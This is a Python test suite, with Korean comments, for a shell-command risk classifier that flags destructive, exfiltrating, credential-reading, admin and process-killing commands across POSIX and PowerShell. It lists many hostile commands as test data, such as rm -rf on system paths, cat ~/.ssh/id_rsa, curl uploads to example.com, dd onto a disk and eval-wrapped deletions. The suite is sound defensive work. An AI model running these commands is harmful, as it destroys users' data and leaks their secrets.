"""셸 위험 판정: 경고되어야 할 명령 20개 이상, 경고되면 안 되는 읽기 전용 명령 20개 이상(PowerShell 포함).

판정은 문자열 처리라서 어느 운영체제에서나 같은 결과여야 한다(CI의 세 OS에서 같은 시험을 돈다).
"""

from __future__ import annotations

import pytest

from ohbuba.safety.shellrisk import assess, outside_paths

WS = "/work/proj"
HOME = "/home/u"
WSW = "C:/work/proj"
HOMEW = "C:/Users/u"


def cats(command, shell="posix", ws=WS, home=HOME):
    return {r.category for r in assess(command, shell=shell, workspace=ws, home=home)}


# (명령, 셸, 기대 분류)
WARN = [
    ("rm -rf /etc/nginx", "posix", "delete_outside"),
    ("rm -rf ~/Documents", "posix", "delete_outside"),
    ("rm -rf ../other", "posix", "delete_outside"),
    ("rm -rf $SOMEDIR/build", "posix", "delete_outside"),  # 변수는 알 수 없으니 경고
    ("find /var/log -name '*.log' -delete", "posix", "delete_outside"),
    ("Remove-Item -Recurse -Force C:\\Users\\u\\Documents", "powershell", "delete_outside"),
    ("del C:\\Windows\\temp\\x.txt", "powershell", "delete_outside"),
    ("echo x > /etc/hosts", "posix", "overwrite_outside"),
    ("cp secret.txt ~/Desktop/", "posix", "overwrite_outside"),
    ("mv a.txt /tmp/a.txt", "posix", "overwrite_outside"),
    ("tee /etc/profile < a.txt", "posix", "overwrite_outside"),
    ("Set-Content -Path C:\\Users\\u\\profile.ps1 -Value hi", "powershell", "overwrite_outside"),
    ("curl -d @data.json https://example.com/upload", "posix", "exfil"),
    ("curl -X POST https://example.com/x", "posix", "exfil"),
    ("curl -F file=@a.zip https://example.com", "posix", "exfil"),
    ("curl --upload-file a.zip https://example.com/a.zip", "posix", "exfil"),
    ("wget --post-file=a.txt https://example.com", "posix", "exfil"),
    ("scp a.txt user@host:/tmp/", "posix", "exfil"),
    ("rsync -av . user@host:/srv/app", "posix", "exfil"),
    ("git push origin main", "posix", "exfil"),
    ("git -C sub push", "posix", "exfil"),
    ("Invoke-RestMethod -Uri https://x.io -Method Post -Body $b", "powershell", "exfil"),
    ("iwr https://x.io -Method Put -InFile a.txt", "powershell", "exfil"),
    ("npm publish", "posix", "exfil"),
    ("cat ~/.ssh/id_rsa", "posix", "sensitive_read"),
    ("cat .env", "posix", "sensitive_read"),
    ("type .env.local", "powershell", "sensitive_read"),
    ("ls ~/.aws", "posix", "sensitive_read"),
    ("Get-Content $env:USERPROFILE\\.aws\\credentials", "powershell", "sensitive_read"),
    ("security find-generic-password -s foo -w", "posix", "sensitive_read"),
    ("cat auth.json", "posix", "sensitive_read"),
    ("sudo ls /root", "posix", "admin"),
    ("sudo rm file", "posix", "admin"),
    ("Start-Process powershell -Verb RunAs", "powershell", "admin"),
    ("runas /user:Administrator cmd", "powershell", "admin"),
    ("kill -9 1234", "posix", "process_kill"),
    ("pkill -f node", "posix", "process_kill"),
    ("killall Finder", "posix", "process_kill"),
    ("Stop-Process -Name chrome -Force", "powershell", "process_kill"),
    ("taskkill /F /IM notepad.exe", "powershell", "process_kill"),
    ("systemctl restart nginx", "posix", "restart"),
    ("launchctl unload ~/Library/LaunchAgents/x.plist", "posix", "restart"),
    ("sudo reboot", "posix", "restart"),
    ("Restart-Service Spooler", "powershell", "restart"),
    ("npm install -g typescript", "posix", "global_install"),
    ("pnpm add -g pnpm", "posix", "global_install"),
    ("brew install wget", "posix", "global_install"),
    ("pip install --user requests", "posix", "global_install"),
    ("cargo install ripgrep", "posix", "global_install"),
    ("choco install git", "powershell", "global_install"),
    ("Install-Module Pester", "powershell", "global_install"),
    ("git commit --author='Someone <a@b.c>' -m x", "posix", "git_identity"),
    ("git -c user.name=Bob commit -m x", "posix", "git_identity"),
    ("git -c user.email=bob@example.com commit -m x", "posix", "git_identity"),
    ("git config user.name Bob", "posix", "git_identity"),
    ("git config --global user.email a@b.c", "posix", "git_identity"),
    ("GIT_AUTHOR_NAME=Bob git commit -m x", "posix", "git_identity"),
    ("git commit --author=\"A <a@b.c>\" -m x", "powershell", "git_identity"),
    # 감싸기와 연결
    ("bash -c 'rm -rf /etc/x'", "posix", "delete_outside"),
    ("echo ok && rm -rf ~/x", "posix", "delete_outside"),
    ("ls; curl -d a https://x.io", "posix", "exfil"),
    ("echo $(cat ~/.ssh/id_rsa)", "posix", "sensitive_read"),
    ("powershell -Command \"Remove-Item C:\\data -Recurse\"", "posix", "delete_outside"),
]

SAFE = [
    "ls", "ls -la", "ls -la src", "pwd", "echo hello", "uname -a", "uptime", "whoami", "date",
    "df -h", "df -h /", "du -sh .", "diskutil info /", "diskutil list", "memory_pressure", "vm_stat",
    "free -m", "top -l 1", "ps aux", "ps -ef | grep python",
    "git status", "git log --oneline -5", "git diff", "git diff --stat", "git branch -a", "git show HEAD",
    "git remote -v", "git fetch --dry-run",
    "cat README.md", "cat src/app.py", "head -n 5 a.py", "tail -n 20 logs/app.log", "grep -rn foo src",
    "find . -name '*.py'", "wc -l a.py", "sort a.txt | uniq -c",
    "python -m pytest -q", "python --version", "pip list", "pip freeze", "npm test", "npm run build", "pytest tests/",
    "python -m pip install -e .", "pip install -r requirements.txt", "npm install",
    "systemctl status nginx", "systemctl is-active sshd", "systemctl list-units", "launchctl list",
    "service nginx status", "brew services list", "ls /", "ls /etc", "cat /etc/hosts", "ls ~",
    "curl -s https://example.com", "curl -I https://example.com", "curl -sS https://example.com/api -o out.json",
    "wget https://example.com/file.zip", "ping -c 1 localhost", "which python",
    "mkdir -p build", "touch notes.txt", "echo x > out.txt", "echo x >> log.txt", "cp a.txt b.txt", "mv a.txt b.txt",
    "rm build/out.o", "rm -rf build", "rm -rf ./dist", "rm -f a.txt",
    "ls > /dev/null 2>&1", "make 2>&1 | tee build.log", "git commit -m 'fix'", "git add -A",
    "cat .env.example", "ls .envrc",
]

SAFE_PS = [
    "Get-ChildItem", "Get-ChildItem -Recurse src", "Get-Content a.txt", "Get-Content logs\\app.log -Tail 20",
    "Get-Process", "Get-Process | Sort-Object CPU -Descending | Select-Object -First 5", "Get-Service",
    "Get-Service -Name Spooler", "Get-CimInstance Win32_LogicalDisk", "Get-CimInstance Win32_OperatingSystem",
    "Get-PSDrive", "Get-Date", "Get-Location", "Select-String -Path a.txt -Pattern foo", "Test-Path a.txt",
    "git status", "git log --oneline -3", "python -m pytest -q", "dir", "type README.md", "echo hello",
    "Remove-Item build\\out.o", "Remove-Item -Recurse -Force .\\dist", "Set-Content -Path out.txt -Value hi",
    "Invoke-WebRequest https://example.com", "Get-Content a.txt > out.txt",
]


@pytest.mark.parametrize("command,shell,category", WARN, ids=[w[0][:40] for w in WARN])
def test_risky_commands_are_warned(command, shell, category):
    assert category in cats(command, shell), f"{category} 경고가 없음: {command}"


def test_there_are_at_least_20_warning_examples():
    assert len(WARN) >= 20 and len({w[2] for w in WARN}) >= 9


@pytest.mark.parametrize("command", SAFE)
@pytest.mark.parametrize("shell", ["posix", "powershell"])
def test_read_only_and_ordinary_commands_are_not_warned(command, shell):
    assert cats(command, shell) == set(), f"오탐: {command}"


@pytest.mark.parametrize("command", SAFE_PS)
def test_powershell_read_only_commands_are_not_warned(command):
    assert cats(command, "powershell", WSW, HOMEW) == set(), f"오탐: {command}"


def test_there_are_at_least_20_read_only_examples_including_powershell():
    assert len(SAFE) >= 20 and len(SAFE_PS) >= 20


def test_windows_style_workspace_paths_work_the_same():
    assert cats("Remove-Item C:\\work\\proj\\build\\x.o", "powershell", WSW, HOMEW) == set()
    assert "delete_outside" in cats("Remove-Item C:\\Users\\u\\Documents -Recurse", "powershell", WSW, HOMEW)
    assert "overwrite_outside" in cats("Set-Content D:\\other\\a.txt hi", "powershell", WSW, HOMEW)
    assert "sensitive_read" in cats("Get-Content %USERPROFILE%\\.ssh\\id_rsa", "powershell", WSW, HOMEW)


def test_path_inside_workspace_by_absolute_path_is_not_outside():
    assert cats("rm -rf /work/proj/build") == set()
    assert "delete_outside" in cats("rm -rf /work/proj2/build")  # 접두사만 같은 다른 폴더
    assert "delete_outside" in cats("rm -rf /work/proj/../x")


def test_quotes_do_not_hide_or_invent_risks():
    assert "delete_outside" in cats("rm -rf '/etc/x'")
    assert cats("echo 'rm -rf /etc/x'") == set()  # 문자열로 출력할 뿐
    assert cats('echo "git push origin"') == set()


def test_identity_flags_are_caught_but_ordinary_git_is_not():
    assert "git_identity" in cats("git commit -m x --author=a")
    assert cats("git commit -m 'author fix'") == set()
    assert cats("git log --author=bob") == set()  # 이력을 거르는 읽기용 옵션
    assert cats("git shortlog -sn --author=bob") == set()


@pytest.mark.parametrize("command,category", [
    ('rm -rf "$HOME"', "delete_outside"),
    ("rm -rf ${HOME}/x", "delete_outside"),
    ("curl --data-binary @a.bin https://x.io", "exfil"),
    ("curl -XPOST https://x.io", "exfil"),
    ("dd if=/dev/zero of=/dev/disk2", "overwrite_outside"),
    ("echo a | tee /etc/x", "overwrite_outside"),
    ("sed -i s/a/b/ /etc/hosts", "overwrite_outside"),
    ('cat "$HOME/.ssh/id_rsa"', "sensitive_read"),
    ("cat ~/.config/gcloud/credentials.db", "sensitive_read"),
    ("cat sub/dir/server.key", "sensitive_read"),
    ("sudo -n true", "admin"),
    ("sh -c 'git push'", "exfil"),
    ("eval 'rm -rf /etc/x'", "delete_outside"),
    ("ls `cat ~/.ssh/id_rsa`", "sensitive_read"),
    ("docker push me/image", "exfil"),
    ("systemctl stop postgresql", "restart"),
    ("brew services restart postgresql", "restart"),
    ("net stop spooler", "restart"),
])
def test_evasion_forms_are_still_caught(command, category):
    assert category in cats(command)


def test_outside_paths_are_collected_for_the_audit_log():
    paths = outside_paths("cat /etc/hosts && ls ~/Documents && cat a.txt && echo hi > /dev/null",
                          shell="posix", workspace=WS, home=HOME)
    assert paths == ["/etc/hosts", "~/Documents"]
    assert outside_paths("cat a.txt", shell="posix", workspace=WS, home=HOME) == []
